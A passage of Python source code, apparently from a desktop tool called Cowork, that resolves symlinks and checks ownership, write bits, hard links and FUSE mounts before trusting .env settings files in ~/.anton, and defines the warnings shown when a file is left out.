    beside the user's in a ``/home`` the user may search but not list, is
    made only where its answer could change the verdict as the walk's paths
    and listings show it, and a failed look refuses the start only where
    the walk found no top that refuses it with no look.
    """
    tops = gate.tops
    listings: _Listings = {}
    at = "/"
    names = list((path if path.is_absolute() else Path.cwd() / path).parts[1:])
    if "/" in tops:
        # Another account's mount at the root folder holds every path.
        return _GateReach(real=os.path.normpath(os.path.join(at, *names)), top="/")
    followed = 0
    while names:
        name = names.pop(0)
        if name == "..":
            at = os.path.dirname(at)
            continue
        step = os.path.join(at, name)
        real = os.path.normpath(os.path.join(step, *names))
        if step in tops:
            return _GateReach(real=real, top=step)
        reach = _reach_at_an_entry(at, name, real, gate, listings, spelled_out=".." not in names)
        if reach is not None:
            return reach
        try:
            target = os.readlink(step)
        except OSError as exc:
            if exc.errno == errno.EINVAL:
                # Not a link.
                at = step
                continue
            # A ".." still to walk past a walk's end leaves the question
            # open: the kernel's lookup ends here, but os.path.realpath
            # takes the name for no link and walks on past that "..".
            if exc.errno in _GATE_WALK_ENDS and ".." not in names:
                return _GateReach(real=real, top=_top_held_at_above_or_inside(at, real, gate, listings))
            raise
        followed += 1
        if followed > _LINKS_FOLLOWED_MAX:
            # The kernel's lookup ends here with ELOOP, but os.path.realpath
            # follows on, so the question stays open.
            raise OSError(errno.ELOOP, os.strerror(errno.ELOOP), str(path))
        link = Path(target)
        if link.is_absolute():
            at = "/"
            names = [*link.parts[1:], *names]
        else:
            names = [*link.parts, *names]
    depth = len(Path(at).parts)
    held = gate.first_held(at, [placed for placed in gate.placed if len(placed.names) > depth], listings, real=at)
    return _GateReach(real=at, top=held.top if held is not None else None)


def _reach_at_an_entry(
    at: str, name: str, real: str, gate: StartGate, listings: _Listings, *, spelled_out: bool
) -> _GateReach | None:
    """Where the start gate's walk stops at ``name`` in the folder it stands in at the path ``at``, by a top that folder may hold as an entry, or by one at, above or inside ``real``; None where it holds none that would stop it.

    ``real`` is the path the walk was walking, from ``name`` on
    (_resolve_beside_others_fuse), and ``spelled_out`` says whether no
    ``..`` is among its names after ``name``. A top stops the walk there
    when the folder holds it as an entry (StartGate.first_held), and its
    own name is ``name``, or the folder's listing leaves open whether a
    lookup of ``name`` reaches it (_tops_the_listing_leaves_open). Only
    those tops are asked about, the first in that order, and the folder's
    listing is read only where a top may sit at one of its entries
    (StartGate.may_hold). So where the listing shows ``name`` and a top's
    own name byte for byte, and the two don't fold to one name, the gate
    asks nothing about that top, and a look that would fail at another
    account's folder above it refuses nothing. Where one of those tops
    needs a look, a top at, above or inside ``real`` by the table's own
    path, such as one inside the folder a link of the user's led to, stops
    the walk first, with no look, when ``spelled_out``.
    """
    names = Path(at).parts
    entries = [
        placed
        for placed in gate.placed
        if len(placed.names) == len(names) + 1 and gate.may_hold(names, placed, listings)
    ]
    on_it = [placed for placed in entries if placed.names[-1] == name]
    beside = [placed.top for placed in entries if placed.names[-1] != name]
    left_open = {left.top: left for left in _tops_the_listing_leaves_open(at, name, beside, listings)}
    by_top = {placed.top: placed for placed in entries}
    held = gate.first_held(
        at, [*on_it, *(by_top[top] for top in left_open)], listings, real=real if spelled_out else None
    )
    if held is None:
        return None
    left = left_open.get(held.top)
    if left is None:
        return _GateReach(real=real, top=held.top)
    missing = os.path.join(at, name) if left.name_unlisted else None
    return _GateReach(real=real, top=held.top, by_listing=True, missing=missing)


def _at_above_or_inside(top: str, real: str) -> bool:
    """Whether the path ``top`` is the path ``real``, a folder above it or an entry inside it."""
    return top == real or real.startswith(top.rstrip("/") + "/") or top.startswith(real.rstrip("/") + "/")


def _top_at_above_or_inside(real: str, tops: frozenset[str]) -> str | None:
    """The first of ``tops``, in order, that is the path ``real``, a folder above it or an entry inside it; None when none is."""
    return next((top for top in sorted(tops) if _at_above_or_inside(top, real)), None)


def _top_on_the_path_as_spelled(path: Path, tops: frozenset[str]) -> str | None:
    """The first of ``tops``, in order, at, above or inside the absolute path ``path`` as it is spelled; None when none is, or when the path holds a ``..``.

    The table names each top by the kernel's own path, every name of it a
    folder rather than a link, so a top whose path starts with ``path``,
    name for name, sits inside the folder ``path`` names, with no look at
    all. StartGate.refuse takes it in place of a look that failed on the
    walk of ``path`` (_HolderUnseen). A path that holds a ``..`` gives
    None, as anton's ``_top_on_the_path_as_spelled`` and cowork's
    ``topOnThePathAsSpelled`` give, so the three start gates refuse such a
    path with the same words. cowork's normalizes the path, and that would
    take a ``..`` up from where a link led, which the spelling doesn't
    show. This one compares the names as they are, so the only top it
    would take there is one at or above a folder the path names before its
    first ``..``, which the kernel's lookup of the path passes. The start is
    refused either way, with the failed look's words in place of the words
    that name that top.
    """
    if not path.is_absolute() or ".." in path.parts:
        return None
    return _top_at_above_or_inside(os.path.join(*path.parts), tops)


def _top_held_at_above_or_inside(at: str, real: str, gate: StartGate, listings: _Listings) -> str | None:
    """The first of the gate's tops that the folder at the path ``at`` holds (StartGate.first_held) and whose path below that folder, joined to ``at``, is the path ``real``, a folder above it or an entry inside it; None when it holds none.

    The start gate's walk ended early, in the folder at ``at``, at the path
    ``real``, with the rest of the path joined on by name
    (_resolve_beside_others_fuse). ``at`` may spell a folder of a top's path
    another way than the table does, as ``SHARE`` for ``share`` on a disk
    that finds both as one folder, so a top inside ``real`` counts by its
    path as the walk spelled it, rather than by the table's. Only a top
    whose path below ``at`` leads at, above or inside ``real`` is asked
    about, so a top beside the rest of the path, such as one deep in
    another account's home folder beside the user's, is passed over with no
    look at that account's folder, and a look there that would fail, such
    as with EIO, refuses nothing. Among the tops asked about, one the
    folder holds with no look is taken first, whatever their order, so a
    look that would fail at a folder that only may hold another refuses
    nothing either. ``listings`` are the listings the walk read, by folder.
    anton's ``_top_held_at_above_or_inside`` and cowork's start gate ask
    about the same tops.
    """
    depth = len(Path(at).parts)
    held = gate.first_held(
        at,
        [
            placed
            for placed in gate.placed
            if len(placed.names) > depth and _at_above_or_inside(os.path.join(at, *placed.names[depth:]), real)
        ],
        listings,
        real=real,
    )
    return held.top if held is not None else None


def _roots_file_in_the_anton_home(path: Path) -> _JudgedFile:
    """How the server takes the file at ``path``, which isn't the user's own, when root may have made it in ``~/.anton``.

    Running anton with sudo leaves entries root owns in ``~/.anton``, and
    root can read every file already, so anton takes such an entry as the
    user's (anton's ``_root_made``), and the server's readers of
    ``~/.anton`` agree with it. That holds only on macOS and Linux, only in a
    ``~/.anton`` the user owns:

    * a regular file root owns with one name, or with a second name only the
      user can have made (_is_own_hard_link), counts as the user's when it
      has no group or other write bit and its modes let the user read it
      (_user_may_read) and the kernel agrees (``os.access``). One with such a
      write bit is ROOTS_WRITABLE: another account may have written it,
      while sudo makes files 0644 or 0600. One the user can't read is
      ROOTS_UNREADABLE.
    * a link root or an administrator owns with one name counts by where it
      leads (_resolve_link): when it leads, through no folder another
      account can write, to a regular file of the user's, or to root's or
      an administrator's with no group or other write bit that the user can
      read. One that leads through such a folder, or to another account's
      entry, is ROOTS_LINK_REFUSED. One that leads to root's or an
      administrator's entry with a write bit is ROOTS_WRITABLE, and one that
      leads to an entry the user can't read or reach, to nothing, to a folder
      or to neither a file nor a folder is ROOTS_UNREADABLE. Any other
      failure of its resolution, such as EIO, is UNCHECKED.

    Root's or an administrator's file or link with another name, which any
    account can give root's file on macOS, is OTHER_NAME. In a ``~/.anton``
    root owns, as running anton with sudo before ``~/.anton`` existed leaves
    it, root's entry with one name never counts, and the user can't remove
    it from root's folder. The warning asks an administrator to verify the
    specific entry (_roots_entry_in_roots_anton_home). Root's
    regular file there that its group or others can write is
    ROOTS_WRITABLE, and so is root's link there that leads to such a file,
    since the warning asks the user to check what the file holds first.
    Root's link there that leads through a folder another account can
    write, or to another account's entry, is ROOTS_LINK_REFUSED. Any other
    entry of root's there is ROOTS_ANTON_HOME, and so is any name there when
    the user can't search that ``~/.anton``, as anton makes it 0700
    (_in_a_folder_the_user_cant_open). Root's or an administrator's other
    entries the rules above don't take are ADMINISTRATORS, such as an
    administrator's file in ``~/.anton``, root's file in a ``~/.anton``
    another account owns, or root's file in any other folder, such as a
    project's ``.anton`` or the Cowork home, so a warning names neither as
    another account's. A name in any other folder the user can't search is
    UNSEARCHABLE_FOLDER. Anything else is
    NOT_THE_USERS: another account's entry, the user's own link to a file
    that isn't the user's or to a folder, and every file for a process that
    runs as root. So is a file that can't be read, here or by an lstat. A
    THE_USERS finding carries the stat of root's file, or of the file root's
    link leads to, and the devices the look met on its way there
    (_JudgedFile.met).
    """
    if os.name == "nt" or os.geteuid() == 0:
        return _JudgedFile(UsersFile.NOT_THE_USERS)
    euid = os.geteuid()
    anton_home = Path.home() / ".anton"
    try:
        with pinned_dir(path.parent) as folder:
            seen = dir_lstat(folder, path.name)
            if seen.st_uid == euid or not is_administrator(seen.st_uid):
                return _JudgedFile(UsersFile.NOT_THE_USERS)
            if (
                not stat.S_ISDIR(seen.st_mode)
                and seen.st_nlink != 1
                and not (seen.st_uid == 0 and stat.S_ISREG(seen.st_mode) and _is_own_hard_link(seen))
            ):
                return _JudgedFile(UsersFile.OTHER_NAME)
            home_owner = _anton_home_owner(folder, anton_home)
            if home_owner != euid:
                if home_owner == 0 and seen.st_uid == 0:
                    return _JudgedFile(
                        _roots_entry_in_roots_anton_home(folder, path.name, seen=seen, anton_home=anton_home)
                    )
                return _JudgedFile(UsersFile.ADMINISTRATORS)
            if stat.S_ISLNK(seen.st_mode):
                return _roots_link_in_the_anton_home(folder, path.name, seen=seen, anton_home=anton_home)
            if seen.st_uid != 0 or not stat.S_ISREG(seen.st_mode):
                return _JudgedFile(UsersFile.ADMINISTRATORS)
            if seen.st_mode & _SHARED_WRITE_BITS:
                return _JudgedFile(UsersFile.ROOTS_WRITABLE)
            # The bits can say yes where the kernel says no: an access list,
            # as macOS keeps, or a group os.getgroups lists that the process
            # doesn't hold, as after the user joined it. A settings chain
            # that kept such a file would fail on its read, so the kernel is
            # asked too, as anton's ``_Owners.root_entry`` asks it.
            if _user_may_read(seen) and os.access(path.name, os.R_OK, dir_fd=folder.fd, follow_symlinks=False):
                return _JudgedFile(UsersFile.THE_USERS, seen, _devices_met(folder, seen))
            return _JudgedFile(UsersFile.ROOTS_UNREADABLE)
    except PermissionError:
        # The folder won't let the user open or search it, so its entry
        # can't be looked up.
        return _JudgedFile(_in_a_folder_the_user_cant_open(path, anton_home))
    except OSError:
        return _JudgedFile(UsersFile.NOT_THE_USERS)


def _roots_entry_in_roots_anton_home(
    folder: PinnedDir, name: str, *, seen: os.stat_result, anton_home: Path
) -> UsersFile:
    """What root's entry ``name`` with one name, whose lstat is ``seen``, is in a ``~/.anton`` root owns, the open ``folder``.

    The user cannot remove an entry from root's folder. A group- or
    world-writable file, including a link to such a file, gets a warning
    to verify its contents first. An unsafe link gets advice to remove
    the link itself. Other cases, including a failed lookup of a link's
    destination, call for an administrator to inspect the specific entry.
    """
    if stat.S_ISLNK(seen.st_mode):
        found = _roots_link_in_the_anton_home(folder, name, seen=seen, anton_home=anton_home).found
        if found in (UsersFile.ROOTS_WRITABLE, UsersFile.ROOTS_LINK_REFUSED):
            return found
        return UsersFile.ROOTS_ANTON_HOME
    if stat.S_ISREG(seen.st_mode) and seen.st_mode & _SHARED_WRITE_BITS:
        return UsersFile.ROOTS_WRITABLE
    return UsersFile.ROOTS_ANTON_HOME


def _in_a_folder_the_user_cant_open(path: Path, anton_home: Path) -> UsersFile:
    """What the entry at ``path`` is when the user may not open or search its folder, so nothing shows whose it is.

    In a ``~/.anton`` root owns, as running anton with sudo before
    ``~/.anton`` existed leaves it, 0700 as anton makes it, that is
    ROOTS_ANTON_HOME. An administrator must inspect the folder before
    attempting any repair. In any other folder it is
    UNSEARCHABLE_FOLDER.
    """
    try:
        held = os.stat(path.parent)
        home = os.stat(anton_home)
    except OSError:
        return UsersFile.UNSEARCHABLE_FOLDER
    if home.st_uid == 0 and os.path.samestat(held, home):
        return UsersFile.ROOTS_ANTON_HOME
    return UsersFile.UNSEARCHABLE_FOLDER


def _anton_home_owner(folder: PinnedDir, anton_home: Path) -> int | None:
    """The owner of the open ``folder`` when it is ``anton_home``, the user's ``~/.anton``; None when it isn't."""
    held = os.fstat(folder.fd)
    try:
        return held.st_uid if os.path.samestat(held, os.stat(anton_home)) else None
    except OSError:
        return None


def _roots_link_in_the_anton_home(
    folder: PinnedDir, name: str, *, seen: os.stat_result, anton_home: Path
) -> _JudgedFile:
    """How the server takes the link ``name`` root or an administrator made in ``~/.anton``, the open ``folder``, by where it leads.

    ``seen`` is the link's lstat. The link is read through ``folder``, and
    resolved from ``~/.anton``'s real path (_resolve_link), which must still
    be the folder held open, and the link must still be the one ``seen``
    found once it is read. Any failure of that, or of the resolution, is
    UNCHECKED: another try may meet none of it. A THE_USERS finding carries
    the stat of the file the link leads to, and the devices of ``folder``,
    the link and every folder and entry its resolution met.
    """
    try:
        target = os.readlink(name, dir_fd=folder.fd)
        here = Path(os.path.realpath(anton_home))
        if not os.path.samestat(os.stat(here), os.fstat(folder.fd)):
            raise OSError(errno.EBUSY, "~/.anton changed while Cowork checked it")
        resolved = _resolve_link(here, target)
        current = dir_lstat(folder, name)
        if not os.path.samestat(current, seen) or current.st_ctime_ns != seen.st_ctime_ns:
            raise OSError(errno.EBUSY, "the link changed while Cowork checked it")
        met = _devices_met(folder, seen) | resolved.met
    except OSError:
        return _JudgedFile(UsersFile.UNCHECKED)
    if resolved.verdict is LinkVerdict.KEPT:
        # A folder the link leads to is no settings file, so it is passed
        # over as one the user can't read as a file.
        if resolved.seen is not None and stat.S_ISREG(resolved.seen.st_mode):
            return _JudgedFile(UsersFile.THE_USERS, resolved.seen, met)
        return _JudgedFile(UsersFile.ROOTS_UNREADABLE)
    if resolved.verdict is LinkVerdict.REFUSED:
        return _JudgedFile(UsersFile.ROOTS_LINK_REFUSED)
    if resolved.verdict is LinkVerdict.WRITABLE:
        return _JudgedFile(UsersFile.ROOTS_WRITABLE)
    return _JudgedFile(UsersFile.ROOTS_UNREADABLE)


#: The most links one resolution follows, the first included, as Linux's
#: MAXSYMLINKS allows. More reads as a loop (_resolve_link).
_LINKS_FOLLOWED_MAX = 40

#: The errors that stop a link's resolution at a folder that passed, so the
#: link leads to nothing the user can read: nothing there, a file on the way,
#: a folder the user may not search, or a loop. Any other error, such as EIO,
#: EMFILE or ENAMETOOLONG, raises (_resolve_link). cowork's
#: ``UNRESOLVED_CODES`` and anton's ``_LEADS_NOWHERE_ERRNOS`` are the same
#: four.
_RESOLUTION_STOPS = frozenset({errno.ENOENT, errno.ENOTDIR, errno.EACCES, errno.ELOOP})

#: The errors that show a name is missing from a sticky folder another
#: account can write, where that account may make it, so a link's
#: resolution refuses the link there (_resolve_link). anton's
#: ``_follow_link`` refuses the same two.
_MISSING_IN_A_STICKY_FOLDER = frozenset({errno.ENOENT, errno.ENOTDIR})


class LinkVerdict(StrEnum):
    """What a link root or an administrator made leads to, by its resolution (_resolve_link)."""

    #: Every folder on the way passed, and it leads to the user's own entry,
    #: or to root's or an administrator's regular file or folder with no
    #: group or other write bit that the user can read. It counts as the
    #: user's.
    KEPT = "kept"
    #: It leads through a folder another account can write, or to an entry
    #: another account owns.
    REFUSED = "refused"
    #: It leads to root's or an administrator's entry with a group or other
    #: write bit.
    WRITABLE = "writable"
    #: It leads to root's or an administrator's entry the user can't read,
    #: or through a folder the user may not search.
    UNREADABLE = "unreadable"
    #: It leads to root's or an administrator's entry that is neither a
    #: regular file nor a folder.
    NOT_A_FILE_OR_FOLDER = "not_a_file_or_folder"
    #: It leads to nothing: a missing entry, a path through a file, or more
    #: than _LINKS_FOLLOWED_MAX links.
    TO_NOTHING = "to_nothing"


class _ResolvedLink(NamedTuple):
    """A link's verdict (_resolve_link), with the entry it leads to when it is KEPT."""

    verdict: LinkVerdict
    #: The entry the link leads to, by a path with no link on it; None unless KEPT.
    path: Path | None = None
    #: That entry's lstat; None unless KEPT.
    seen: os.stat_result | None = None
    #: The devices of every folder and entry the resolution looked at on its
    #: way to that entry, that entry's included, so a settings check can tell
    #: that none is on a FUSE mount another account made, whose program
    #: reports whatever owner and mode it likes (_JudgedFile.met).
    met: frozenset[int] = frozenset()


def _resolve_link(folder: Path, target: str) -> _ResolvedLink:
    """Judge a link that root or an administrator made by where it leads, on POSIX.

    ``folder`` is the link's own folder, by a path with no link on it, and
    ``target`` what the link holds. The link is resolved as the kernel
    resolves it, one name at a time, from ``folder`` or from ``/`` for an
    absolute ``target``, following each link on the way, at most
    _LINKS_FOLLOWED_MAX links in all. Each folder a name is looked up in must
    be one no other account can write (account_directory.exposure_of), since
    such an account could rename that name and put its own in its place. A
    sticky folder that only its write bits expose, such as ``/tmp``, passes
    when the entry looked up in it is root's or the user's, since in it only
    an entry's owner may rename the entry.

    It is KEPT when every folder passed and the entry it leads to is the
    user's own, or is root's or an administrator's regular file or folder
    with no group or other write bit that the user can read, by its mode
    bits (_user_may_read) and by the kernel (``os.access``, which asks to
    search a folder too). It is REFUSED when a folder on the way failed,
    another account owns the entry, or a name is missing from a sticky
    folder another account can write, where that account may make it
    (_MISSING_IN_A_STICKY_FOLDER). Anything else is a LinkVerdict that the
    caller passes over alone: root's or an administrator's entry with a
    write bit (WRITABLE), one the user can't read or a folder on the way the
    user may not search (UNREADABLE), one that is neither a file nor a folder
    (NOT_A_FILE_OR_FOLDER), and a link to nothing or a loop (TO_NOTHING).
    A verdict the resolution reached at its end carries the devices of every
    folder and entry it looked at (_ResolvedLink.met). Any other error, such
    as EIO, EMFILE or ENAMETOOLONG, raises the OSError, for the caller's own
    "try again" (_RESOLUTION_STOPS).
    """
    user = os.geteuid()
    followed = 1
    current = folder
    current_seen = os.stat(current)
    parts = _link_parts(target)
    if target.startswith("/"):
        current, current_seen = Path("/"), os.stat("/")
    met = {current_seen.st_dev}
    while parts:
        part = parts.pop(0)
        if part == "..":
            current = current.parent
            try:
                current_seen = os.stat(current)
            except OSError as exc:
                return _stopped(exc)
            met.add(current_seen.st_dev)
            continue
        exposure = exposure_of(current_seen)
        sticky = bool(current_seen.st_mode & stat.S_ISVTX)
        if exposure is Exposure.ANOTHER_OWNER or (exposure is not None and not sticky):
            return _ResolvedLink(LinkVerdict.REFUSED)
        entry = current / part
        try:
            seen = os.lstat(entry)
        except OSError as exc:
            # In a sticky folder another account can write, another account
            # may make the missing entry: nothing shows it is root's or the
            # user's. Any other error stops the resolution as it does in any
            # folder, as anton's does: a look the user may not make, or a
            # loop, leads to nothing the user can read, and an error such as
            # EIO raises, for the caller's "try again".
            if exposure is not None and exc.errno in _MISSING_IN_A_STICKY_FOLDER:
                return _ResolvedLink(LinkVerdict.REFUSED)
            return _stopped(exc)
        if exposure is not None and seen.st_uid not in (0, user):
            return _ResolvedLink(LinkVerdict.REFUSED)
        met.add(seen.st_dev)
        if stat.S_ISLNK(seen.st_mode):
            followed += 1
            if followed > _LINKS_FOLLOWED_MAX:
                return _ResolvedLink(LinkVerdict.TO_NOTHING)
            try:
                held = os.readlink(entry)
            except OSError as exc:
                return _stopped(exc)
            if held.startswith("/"):
                current, current_seen = Path("/"), os.stat("/")
                met.add(current_seen.st_dev)
            parts[:0] = _link_parts(held)
            continue
        if parts:
            if not stat.S_ISDIR(seen.st_mode):
                return _ResolvedLink(LinkVerdict.TO_NOTHING)
            current, current_seen = entry, seen
            continue
        return _judge_link_end(entry, seen)._replace(met=frozenset(met))
    # The target ended at a folder, through ``..``.
    return _judge_link_end(current, current_seen)._replace(met=frozenset(met))


def _link_parts(target: str) -> list[str]:
    """The names a link's ``target`` holds, in order, without the empty ones and ``.``."""
    return [part for part in target.split("/") if part not in ("", ".")]


def _stopped(exc: OSError) -> _ResolvedLink:
    """The verdict for a resolution an error stopped (_RESOLUTION_STOPS); any other error raises it again."""
    if exc.errno not in _RESOLUTION_STOPS:
        raise exc
    return _ResolvedLink(LinkVerdict.UNREADABLE if exc.errno == errno.EACCES else LinkVerdict.TO_NOTHING)


def _judge_link_end(path: Path, seen: os.stat_result) -> _ResolvedLink:
    """The verdict for the entry at ``path``, whose lstat is ``seen``, that a link's resolution reached through folders that passed."""
    if seen.st_uid == os.geteuid():
        return _ResolvedLink(LinkVerdict.KEPT, path, seen)
    if not is_administrator(seen.st_uid):
        return _ResolvedLink(LinkVerdict.REFUSED)
    if not (stat.S_ISREG(seen.st_mode) or stat.S_ISDIR(seen.st_mode)):
        return _ResolvedLink(LinkVerdict.NOT_A_FILE_OR_FOLDER)
    if seen.st_mode & _SHARED_WRITE_BITS:
        return _ResolvedLink(LinkVerdict.WRITABLE)
    wanted = os.R_OK | os.X_OK if stat.S_ISDIR(seen.st_mode) else os.R_OK
    if not _user_may_read(seen) or not os.access(path, wanted, follow_symlinks=False):
        return _ResolvedLink(LinkVerdict.UNREADABLE)
    return _ResolvedLink(LinkVerdict.KEPT, path, seen)


def _user_may_read(st: os.stat_result) -> bool:
    """Whether POSIX modes let the user read an entry another account owns, whose lstat is ``st``; for a folder, read and search it.

    The group's bits decide when the user is in the entry's group, and the
    others' bits when not. Access lists, such as macOS's, are not read here:
    each caller asks the kernel as well. anton's ``_users_access`` reads the
    same bits.
    """
    folder = stat.S_ISDIR(st.st_mode)
    if st.st_gid == os.getegid() or st.st_gid in os.getgroups():
        wanted = stat.S_IRGRP | (stat.S_IXGRP if folder else 0)
    else:
        wanted = stat.S_IROTH | (stat.S_IXOTH if folder else 0)
    return st.st_mode & wanted == wanted


#: Why a settings chain leaves a ``.env`` file out, by what
#: check_the_users_file found, each naming the file as its one argument. Each
#: one for an entry root left calls for a targeted repair.
_SETTINGS_FILE_LEFT_OUT = {
    UsersFile.ROOTS_UNREADABLE: (
        "Left %s out of the settings: root or an administrator left it, as running anton with sudo can, and it is "
        "no file you can read. "
        f"{ROOTS_ANTON_HOME_FIX} Restart Cowork"
    ),
    UsersFile.ROOTS_WRITABLE: (
        "Left %s out of the settings: root or an administrator left it, as running anton with sudo can, and its "
        "group or others can write it or the file it leads to. Another account may have written it. Verify its "
        "contents before use. "
        f"{ROOTS_ANTON_HOME_FIX} Restart Cowork"
    ),
    UsersFile.ROOTS_LINK_REFUSED: (
        "Left %s out of the settings: root or an administrator made it, and another account owns or can change "
        "what it leads to. "
        f"{ROOTS_ANTON_HOME_FIX} Restart Cowork"
    ),
    UsersFile.UNCHECKED: (
        "Left %s out of the settings: root or an administrator made it, and Cowork couldn't check what it leads "
        "to. Restart Cowork to try again"
    ),
    UsersFile.ROOTS_ANTON_HOME: (
        "Left %s out of the settings: root owns the ~/.anton that holds it, as running anton with sudo before "
        "~/.anton existed can leave it, and Cowork takes root's entries only in a ~/.anton you own. "
        f"{ROOTS_ANTON_HOME_FIX} Restart Cowork"
    ),
    UsersFile.UNSEARCHABLE_FOLDER: (
        "Left %s out of the settings: Cowork can't look in the folder that holds it, so it can't tell whose file "
        "it is. Make that folder one you can open, or ask an administrator to, and restart Cowork"
    ),
    UsersFile.OTHER_NAME: (
        "Left %s out of the settings: root or an administrator owns it, and it has another name, which another "
        "account may have made. "
        f"{OTHER_NAME_FIX} Restart Cowork"
    ),
    UsersFile.ADMINISTRATORS: (
        "Left %s out of the settings: root or an administrator owns it, and Cowork takes such an entry as yours "
        "only in a ~/.anton you own, as a regular file root made there or a link root or an administrator made "
        "there. "
        f"{ROOTS_ANTON_HOME_FIX} Restart Cowork"
    ),
    UsersFile.NOT_THE_USERS: (
        "Left %s out of the settings: another account owns it, or it is a link to a file that isn't "
        "yours. Remove it, or ask an administrator to, and restart Cowork"
    ),
    UsersFile.OTHERS_FUSE: (
        "Left %s out of the settings: it sits on a filesystem another account mounted, whose program reports "
        "whatever owner and mode it likes. Ask an administrator to unmount it, and restart Cowork"
    ),
    UsersFile.MOUNT_UNCHECKED: (
        "Left %s out of the settings: Cowork couldn't check whether it sits on a filesystem another account "
        "mounted. Restart Cowork to try again"
    ),
}


def env_file_may_be_read(path: Path) -> bool:
    """Whether a settings chain may keep the ``.env`` file at ``path``: it is missing, or it counts as the user's.

    A missing file stays in a chain, which reads it once Cowork writes one
    there, and so does the user's own link to nothing, whose file the chain
    reads once it is there and the user's own (check_the_named_file). A file counts as the user's as check_the_users_file says, root's
    ``~/.anton/.env`` that the user can use included. Any other file is left
    out, with a warning that names it from ``~`` when it is in the home
    folder and says why (_SETTINGS_FILE_LEFT_OUT): one another account
    planted while an older build left its folder open, or a link to another
    account's file, and, in ``~/.anton``, root's file the user can't read or
    whose group or others can write it, and root's link that leads through a
    folder another account can write or to such a file. The warning for an
    entry root left asks an administrator to verify the specific entry
    and any other names it has. An unsafe link can be removed without
    changing its target. A file another account could have written needs
    a content check before use. Changing the owner of a file with several
    names would change it at every name (OTHER_NAME). A name in a folder
    the user can't search is left out too, so no reader of the
    chain raises a PermissionError at it: in a ``~/.anton`` root owns, as
    anton leaves it 0700 after a run with sudo, with advice to check it
    (ROOTS_ANTON_HOME), and elsewhere with a warning that says Cowork can't
    look in its folder (UNSEARCHABLE_FOLDER). Those two are for macOS and
    Linux: on Windows such a name is left out as another account's
    (NOT_THE_USERS) unless its owner can be read as the user's. On Linux,
    a file on a FUSE mount another account made, or a link to one, is left
    out with a warning that says so and to have it unmounted (OTHERS_FUSE),
    whatever owner its program reports, and so is one whose mount couldn't
    be checked, with a warning to try again (MOUNT_UNCHECKED).
    """
    found = check_the_named_file(path)
    if found is None or found is UsersFile.THE_USERS:
        return True
    logger.warning(
        _SETTINGS_FILE_LEFT_OUT[found],
        shown_from_home(path),
        extra={"event": "settings_file_left_out", "reason": found.value},
    )
    return False


#: Why a settings chain leaves out a ``.env`` file whose name held another
#: file at each open than the one its check had just judged, naming the
#: file as its one argument (read_settings_file).
_SETTINGS_FILE_CHANGED = (
    "Left %s out of the settings: another file took its place each time Cowork read it, as when another account "
    "replaces it. Restart Cowork to try again"
)

#: How many times read_checked_file checks and opens a file again when the
#: file it opened isn't the one its check judged, as when a write renames a
#: new file over the name between the two.
_SETTINGS_FILE_READ_TRIES = 3

#: The names and reasons read_settings_file has warned of, so a file left
#: out at every settings object a process builds is named once.
_SETTINGS_FILES_WARNED: set[tuple[str, str]] = set()


class CheckedRead(NamedTuple):
    """What read_checked_file found at a file's name."""

    #: The bytes of the file the check judged; None for a missing file and for one left out.
    data: bytes | None = None
    #: What check_the_users_file found for a file it left out, or what the
    #: opened file's own mount is when that leaves it out
    #: (_opened_files_mount); None otherwise.
    found: UsersFile | None = None
    #: True for a file left out because another file took its name at each try.
    changed: bool = False


def read_checked_file(path: Path) -> CheckedRead:
    """The bytes of the file at ``path`` when it counts as the user's, read from the very file the check judged.

    For a reader that reads a file in a folder from before the upgrade again
    and again by name, such as a desktop settings chain, which reads each of
    its files at every settings object it builds, or anton's data sources,
    which read ``~/.anton/datasources.md`` at every registry they build.
    Each read checks the file again, as check_the_users_file does, root's
    file in ``~/.anton`` that the user can use included. It then opens the
    name, following a link there as the check does, and reads only when the
    opened file is the one the check judged (_opened_is_the_judged_file). So
    a file another account renamed over the name after an earlier check is
    never read, and a change the user or the server makes later still is.

    No data for a missing file, or for one that doesn't count, whose
    finding it gives (``found``), or when the opened file is another one
    each of _SETTINGS_FILE_READ_TRIES times (``changed``): the caller names
    one it leaves out. A name in a folder the user can't search doesn't
    count (_anything_at), such as one in a ``~/.anton`` root owns
    (ROOTS_ANTON_HOME), and the user's own link to nothing reads as a
    missing file (_the_users_link_to_nothing). On Linux each read's check
    reads the mount table before and after it looks at the file
    (_judge_the_users_file), so a file on a FUSE mount another account made
    after an earlier check, or while this one looked, doesn't count either
    (OTHERS_FUSE). A mount made after the check gives the opened file
    another device than the file the check judged, so the read checks
    again, and the read then finds the opened file's own mount in a table
    read after the open, so a mount removed and made again on the same
    device in between doesn't count either (_opened_files_mount). When the
    open fails at each try, its
    last error raises, and so does an error of the read, as a read by name
    raised them.
    """
    failure: OSError | None = None
    for _ in range(_SETTINGS_FILE_READ_TRIES):
        if not _anything_at(path):
            return CheckedRead()
        judged = _judge_the_users_file(path)
        if _the_users_link_to_nothing(path, found=judged.found):
            return CheckedRead()
        if judged.found is not UsersFile.THE_USERS:
            return CheckedRead(found=judged.found)
        try:
            fd = open_fd(path, os.O_RDONLY | O_NONBLOCK)
        except OSError as exc:
            # Another file may have taken the name since the check, one that
            # leads nowhere or that the user can't read: check it again.
            failure = exc
            continue
        failure = None
        with os.fdopen(fd, "rb") as stream:
            if _opened_is_the_judged_file(fd, path, judged=judged.seen):
                mount = _opened_files_mount(fd)
                if mount is not None:
                    return CheckedRead(found=mount)
                return CheckedRead(data=stream.read())
    if failure is not None:
        raise failure
    return CheckedRead(changed=True)


def read_settings_file(path: Path) -> bytes | None:
    """The bytes of the ``.env`` file at ``path`` when it counts as the user's, read from the very file the check judged (read_checked_file).

    For a desktop settings chain, which reads each of its files again at
    every settings object it builds, the server's own settings and anton's
    AntonSettings alike. None for a missing file, and for one that doesn't
    count, which is named once per process with the reason
    (_SETTINGS_FILE_LEFT_OUT), as env_file_may_be_read names one. When the
    opened file is another one each of _SETTINGS_FILE_READ_TRIES times, it
    is left out too, named once with _SETTINGS_FILE_CHANGED. When the open
    fails at each try, its last error raises, and so does an error of the
    read, as the chain's read by name raised them.
    """
    read = read_checked_file(path)
    if read.found is not None:
        _warn_settings_file_left_out_once(path, read.found.value, _SETTINGS_FILE_LEFT_OUT[read.found])
    elif read.changed:
        _warn_settings_file_left_out_once(path, "changed", _SETTINGS_FILE_CHANGED)
    return read.data


def _opened_is_the_judged_file(
    fd: int, path: Path, *, judged: os.stat_result | None, strict: bool = False
) -> bool:
    """Whether the file open as ``fd`` is the one check_the_users_file judged at ``path``, whose stat is ``judged``.

    On macOS and Linux it must be the same file, by its device and number,
    with the same owner, so a file another account made where the judged
    one was never passes, even one its disk gave the same number. Windows
